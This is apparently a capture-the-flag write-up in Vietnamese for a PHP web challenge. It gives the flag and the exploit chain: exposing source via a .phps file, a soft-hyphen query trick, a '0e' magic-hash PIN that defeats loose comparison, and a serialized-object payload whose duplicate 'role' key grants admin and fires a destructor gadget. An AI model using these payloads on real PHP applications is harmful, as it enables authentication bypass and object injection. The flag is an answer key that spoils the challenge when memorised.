Flag:

```text
brunner{php_was_a_web_framework_and_a_fever_dream}
```

Payload khai thác:

- `/index.phps` làm lộ source.
- Query dùng soft hyphen: `%C2%ADd%20webhotel.legacy%3D1`
- `staff_pin=240610708` có MD5 dạng `0e...`, bypass so sánh lỏng.
- Serialized object chứa `role=guest` trước để qua regex, rồi `role=admin` sau để PHP deserialize ghi đè.
- `Receipt` chứa `Voucher`, destructor in flag.

Serialized object:

```text
O:7:"Booking":4:{s:4:"user";s:4:"test";s:4:"role";s:5:"guest";s:4:"role";s:5:"admin";s:7:"receipt";O:7:"Receipt":2:{s:15:"flushOnShutdown";b:0;s:7:"voucher";O:7:"Voucher":0:{}}}
```